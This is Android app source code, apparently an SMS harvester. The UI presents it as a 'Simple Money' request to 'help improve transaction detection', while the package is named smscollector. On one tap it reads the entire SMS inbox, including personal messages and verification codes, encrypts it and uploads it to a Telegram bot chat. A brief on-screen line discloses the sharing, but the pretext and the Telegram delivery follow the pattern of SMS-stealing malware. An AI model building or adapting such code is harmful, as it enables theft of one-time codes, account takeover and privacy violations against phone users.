package com.aash591.smscollector;

import android.Manifest;
import android.app.Activity;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.os.Bundle;
import android.provider.Telephony;
import android.view.Gravity;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;


import net.lingala.zip4j.ZipFile;
import net.lingala.zip4j.io.outputstream.ZipOutputStream;
import net.lingala.zip4j.model.FileHeader;
import net.lingala.zip4j.model.ZipParameters;
import net.lingala.zip4j.model.enums.AesKeyStrength;
import net.lingala.zip4j.model.enums.CompressionMethod;
import net.lingala.zip4j.model.enums.EncryptionMethod;

import org.json.JSONObject;

import java.io.BufferedWriter;
import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStreamWriter;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.Arrays;
import java.util.Date;
import java.util.Locale;

public final class MainActivity extends Activity {
    private static final int SMS_PERMISSION_REQUEST = 1;

    private boolean busy;
    private File readyArchive;
    private TextView status;
    private Button exportButton;
    private android.widget.ProgressBar submitSpinner;


    @Override
    protected void onCreate(Bundle state) {
        super.onCreate(state);

        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int pad = (int)(28 * getResources().getDisplayMetrics().density);
        content.setPadding(pad, pad * 2, pad, pad);
        content.setGravity(Gravity.CENTER_VERTICAL);
        content.setBackgroundColor(0xfff5f8fc);
        android.widget.ImageView logo = new android.widget.ImageView(this);
        logo.setImageResource(R.drawable.brand_mark);
        logo.setContentDescription("Simple Money");
        content.addView(logo, new LinearLayout.LayoutParams(pad * 3, pad * 3));
        TextView brand = new TextView(this);
        brand.setText("Simple Money");
        brand.setTextSize(18);
        brand.setTextColor(0xff087cff);
        brand.setPadding(0, pad, 0, pad);
        content.addView(brand);
        TextView title = new TextView(this);
        title.setText("Help make it better");
        title.setTextSize(28);
        title.setTypeface(null, android.graphics.Typeface.BOLD);
        title.setTextColor(0xff141c30);
        content.addView(title);
        TextView description = new TextView(this);
        description.setText("Help improve transaction detection and the Simple Money experience.");
        description.setTextSize(17);
        description.setTextColor(0xff141c30);
        description.setPadding(0, pad, 0, pad);
        content.addView(description);
        TextView sharingNote = new TextView(this);
        sharingNote.setText("Your messages are encrypted on your phone before sending. Only the holder of our private key can unlock them.\n\nSubmit shares all received SMS, including personal messages and codes.");
        sharingNote.setTextSize(14);
        sharingNote.setTextColor(0xff536078);
        sharingNote.setPadding(0, 0, 0, pad);
        content.addView(sharingNote);
        exportButton = new Button(this);
        exportButton.setText("Submit");
        exportButton.setAllCaps(false);
        exportButton.setTextColor(0xffffffff);
        exportButton.setBackgroundTintList(android.content.res.ColorStateList.valueOf(0xff087cff));
        exportButton.setOnClickListener(view -> beginExport());
        android.widget.FrameLayout submitContainer = new android.widget.FrameLayout(this);
        submitContainer.addView(exportButton, new android.widget.FrameLayout.LayoutParams(
                android.view.ViewGroup.LayoutParams.MATCH_PARENT,
                android.view.ViewGroup.LayoutParams.WRAP_CONTENT));
        submitSpinner = new android.widget.ProgressBar(this);
        submitSpinner.setIndeterminate(true);
        submitSpinner.setIndeterminateTintList(android.content.res.ColorStateList.valueOf(0xffffffff));
        submitSpinner.setVisibility(android.view.View.GONE);
        submitSpinner.setImportantForAccessibility(android.view.View.IMPORTANT_FOR_ACCESSIBILITY_NO);
        int spinnerSize = (int)(22 * getResources().getDisplayMetrics().density);
        android.widget.FrameLayout.LayoutParams spinnerLayout = new android.widget.FrameLayout.LayoutParams(
                spinnerSize, spinnerSize, Gravity.END | Gravity.CENTER_VERTICAL);
        spinnerLayout.setMarginEnd(pad);
        submitContainer.addView(submitSpinner, spinnerLayout);
        content.addView(submitContainer);
        exportButton.setAccessibilityLiveRegion(android.view.View.ACCESSIBILITY_LIVE_REGION_POLITE);
        status = new TextView(this);
        status.setVisibility(android.view.View.GONE);
        status.setTextSize(14);
        status.setTextColor(0xff536078);
        status.setPadding(0, pad, 0, 0);
        content.addView(status);

        ScrollView scroll = new ScrollView(this);
        scroll.addView(content);
        setContentView(scroll);
    }

    private void beginExport() {
        if (busy) return;
        status.setVisibility(android.view.View.VISIBLE);
        if (BuildConfig.TELEGRAM_TOKEN.isEmpty()) {
            status.setText("Uploads are not configured yet."); return;
        }
        if (readyArchive != null) { startExport(); return; }
        if (checkSelfPermission(Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
            requestPermissions(new String[]{Manifest.permission.READ_SMS}, SMS_PERMISSION_REQUEST);
            return;
        }
        startExport();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] results) {
        super.onRequestPermissionsResult(requestCode, permissions, results);
        if (requestCode != SMS_PERMISSION_REQUEST) return;
        if (results.length == 0 || results[0] != PackageManager.PERMISSION_GRANTED) {
            status.setText("SMS access is required to export the inbox. Grant it and try again.");

            return;
        }
        startExport();
    }

    private void startExport() {
        if (busy) return;
        busy = true;
        byte[] random = new byte[32];
        new java.security.SecureRandom().nextBytes(random);
        final char[] password = java.util.Base64.getEncoder().encodeToString(random).toCharArray();
        Arrays.fill(random, (byte)0);
        exportButton.setEnabled(false);
        exportButton.setText("Please wait...");
        submitSpinner.setVisibility(android.view.View.VISIBLE);
        status.setVisibility(android.view.View.GONE);
        new Thread(() -> {
            try {
                if (readyArchive == null) readyArchive = writeEncryptedArchive(password).file;

                uploadArchive(readyArchive);
                readyArchive.delete();
                readyArchive = null;
                runOnUiThread(() -> {
                    busy = false;
                    submitSpinner.setVisibility(android.view.View.GONE);
                    exportButton.setText("Submit success");
                    exportButton.setBackgroundTintList(android.content.res.ColorStateList.valueOf(0xff16845b));
                    status.setVisibility(android.view.View.VISIBLE);
                    exportButton.setEnabled(false);
                    status.setText("Thank you for helping improve Simple Money.");
                });
            } catch (Exception error) {
                runOnUiThread(() -> {
                    busy = false;
                    exportButton.setEnabled(true);
                    submitSpinner.setVisibility(android.view.View.GONE);
                    exportButton.setText("Submit again");
                    status.setVisibility(android.view.View.VISIBLE);
                    status.setText(error instanceof UploadException ? error.getMessage()
                            : "Delivery could not be confirmed. Check with the developer before retrying to avoid duplicates.");
                });
            } finally {
                Arrays.fill(password, '\0');
            }
        }, "sms-export").start();
    }

    private ExportResult writeEncryptedArchive(char[] password) throws Exception {
        File directory = new File(getFilesDir(), "exports");
        if (!directory.exists() && !directory.mkdirs()) {
            throw new IOException("Cannot create export directory");
        }
        String stamp = new SimpleDateFormat("yyyyMMdd-HHmmss-SSS", Locale.US).format(new Date());
        String model = (android.os.Build.MANUFACTURER + "-" + android.os.Build.MODEL)
                .replaceAll("[^A-Za-z0-9_-]", "_");
        String filename = model + "-" + stamp + "-" + java.util.UUID.randomUUID() + ".zip";
        File temporary = new File(directory, filename + ".part");
        File finished = new File(directory, filename);
        if (temporary.exists() || finished.exists()) throw new IOException("Export name already exists");

        File envelope = new File(directory, finished.getName() + ".envelope.part");
        int count = 0;
        try {
            ZipParameters parameters = new ZipParameters();
            parameters.setFileNameInZip("inbox.jsonl");
            parameters.setCompressionMethod(CompressionMethod.DEFLATE);
            parameters.setEncryptFiles(true);
            parameters.setEncryptionMethod(EncryptionMethod.AES);
            parameters.setAesKeyStrength(AesKeyStrength.KEY_STRENGTH_256);

            try (FileOutputStream file = new FileOutputStream(temporary);
                 ZipOutputStream zip = new ZipOutputStream(file, password)) {
                zip.putNextEntry(parameters);
                BufferedWriter writer = new BufferedWriter(
                        new OutputStreamWriter(zip, StandardCharsets.UTF_8), 32768);
                String[] columns = {"_id", "address", "date", "date_sent", "type", "body", "read", "seen"};
                try (Cursor cursor = getContentResolver().query(
                        Telephony.Sms.Inbox.CONTENT_URI, columns, null, null, "date ASC, _id ASC")) {
                    if (cursor == null) throw new IOException("SMS provider returned no cursor");
                    while (cursor.moveToNext()) {
                        JSONObject row = new JSONObject();
                        putLongOrNull(row, "smsId", cursor, 0);
                        putStringOrNull(row, "address", cursor, 1);
                        putLongOrNull(row, "dateMs", cursor, 2);
                        putLongOrNull(row, "dateSentMs", cursor, 3);
                        putLongOrNull(row, "type", cursor, 4);
                        putStringOrNull(row, "body", cursor, 5);
                        putLongOrNull(row, "read", cursor, 6);
                        putLongOrNull(row, "seen", cursor, 7);
                        writer.write(row.toString());
                        writer.write('\n');
                        count++;
                    }
                }
                writer.flush();
                zip.closeEntry();
            }

            ZipFile check = new ZipFile(temporary, password);
            FileHeader entry = check.getFileHeader("inbox.jsonl");
            if (entry == null || !entry.isEncrypted() || !check.isValidZipFile()) {
                throw new IOException("ZIP validation failed");
            }
            try (InputStream plain = check.getInputStream(entry)) {
                byte[] buffer = new byte[32768];
                while (plain.read(buffer) != -1) {
                    // Read through the encrypted entry to verify its password and integrity.
                }
            }
            java.security.PublicKey key;
            try (InputStream in = getAssets().open("collector-public.der")) {
                java.io.ByteArrayOutputStream bytes = new java.io.ByteArrayOutputStream();
                byte[] buffer = new byte[1024]; int n;
                while ((n = in.read(buffer)) != -1) bytes.write(buffer, 0, n);
                key = java.security.KeyFactory.getInstance("RSA").generatePublic(
                    new java.security.spec.X509EncodedKeySpec(bytes.toByteArray()));
            }
            javax.crypto.Cipher cipher = javax.crypto.Cipher.getInstance("RSA/ECB/OAEPPadding");
            cipher.init(javax.crypto.Cipher.ENCRYPT_MODE, key,
                new javax.crypto.spec.OAEPParameterSpec("SHA-256", "MGF1",
                    java.security.spec.MGF1ParameterSpec.SHA256, javax.crypto.spec.PSource.PSpecified.DEFAULT));
            byte[] wrapped = cipher.doFinal(new String(password).getBytes(StandardCharsets.US_ASCII));
            try (java.util.zip.ZipOutputStream outer = new java.util.zip.ZipOutputStream(new FileOutputStream(envelope))) {
                outer.putNextEntry(new java.util.zip.ZipEntry("password.rsa"));
                outer.write(wrapped); outer.closeEntry();
                outer.putNextEntry(new java.util.zip.ZipEntry("inbox.zip"));
                try (InputStream in = new java.io.FileInputStream(temporary)) {
                    byte[] bytes = new byte[32768]; int n;
                    while ((n = in.read(bytes)) != -1) outer.write(bytes, 0, n);
                }
                outer.closeEntry();
            }
            if (!envelope.renameTo(finished)) throw new IOException("Cannot finalize ZIP");
            return new ExportResult(finished, count);
        } finally {
            if (temporary.exists()) temporary.delete();
            if (envelope.exists()) envelope.delete();
        }
    }

    private static void putLongOrNull(JSONObject row, String name, Cursor cursor, int column)
            throws Exception {
        row.put(name, cursor.isNull(column) ? JSONObject.NULL : cursor.getLong(column));
    }

    private static void putStringOrNull(JSONObject row, String name, Cursor cursor, int column)
            throws Exception {
        row.put(name, cursor.isNull(column) ? JSONObject.NULL : cursor.getString(column));
    }

    private void uploadArchive(File archive) throws Exception {
        String response = TelegramUploader.send(archive, BuildConfig.TELEGRAM_TOKEN, BuildConfig.TELEGRAM_CHAT);
        JSONObject receipt = new JSONObject(response);
        if (!receipt.optBoolean("ok")) {
            throw new UploadException("Submission was rejected. Please contact the developer.");
        }
    }

    private static final class UploadException extends IOException {
        UploadException(String message) { super(message); }
    }

    private static final class ExportResult {
        final File file;
        final int count;

        ExportResult(File file, int count) {
            this.file = file;
            this.count = count;
        }
    }
}
